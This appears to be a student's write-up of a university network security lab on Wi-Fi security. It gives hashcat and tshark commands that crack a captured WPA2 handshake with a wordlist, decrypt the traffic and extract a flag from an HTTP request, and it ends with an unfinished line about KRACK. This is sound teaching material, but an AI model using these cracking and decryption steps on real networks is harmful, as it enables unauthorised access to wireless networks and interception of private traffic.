# Network Security Lab 03
Third lab of the M.Sc Network Security course on Wi-Fi Security.

# TASK 1: Crack the office Wi-Fi (`hashcat` & `tshark`)

```bash
hashcat -m 22000 6101818c491b5f878f7053f4abfdddf5.hc22000 acme_codes.txt
```
Runs a WPA/WPA2 dictionary attack (mode `22000`) against the converted `.hc22000` capture using the `acme_codes.txt` wordlist (`Acme` followed by 6 digits).
Recovers three handshake entries across three stations connected to the AP, yielding two candidate passphrases (`Acme081731` and `Acme617446`).

```bash
tshark -r capture-4.pcap -Y "eapol and wlan.addr == <MAC_AP>" -T fields -e frame.number -e wlan.sa -e wlan.da -e wlan_rsna_eapol.keydes.key_info
```
Filters `capture-4.pcap` for EAPOL frames involving the target Access Point and extracts frame numbers, source/destination MACs, and key information flags.
Reveals that `Acme617446` halted after Message 2 (rejected), whereas `Acme081731` completed all four handshake messages and confirmed station association.

```bash
tshark -r capture-4.pcap -o wlan.enable_decryption:TRUE -o 'uat:80211_keys:"wpa-pwd","Acme081731:Acme-WiFi"' -Y "http.request" -O http
```
Decrypts the 802.11 traffic using the valid `Acme081731` passphrase and expands the HTTP layer for all client requests.
Identifies frame `882` as a `POST` request sent to `http://intranet.acme.test/api/notes`.

```bash
tshark -r capture-4.pcap -o wlan.enable_decryption:TRUE -o 'uat:80211_keys:"wpa-pwd","Acme081731:Acme-WiFi"' -Y "frame.number == 882" -O http,data-text-lines
```
Isolates decrypted frame `882` and expands both the HTTP headers and the `text/plain` payload layer (`data-text-lines`).
Displays the plaintext `POST` request body containing the `netsec{...}` flag.

: KRACK key reinstallation and keystream reuse in CCMP.
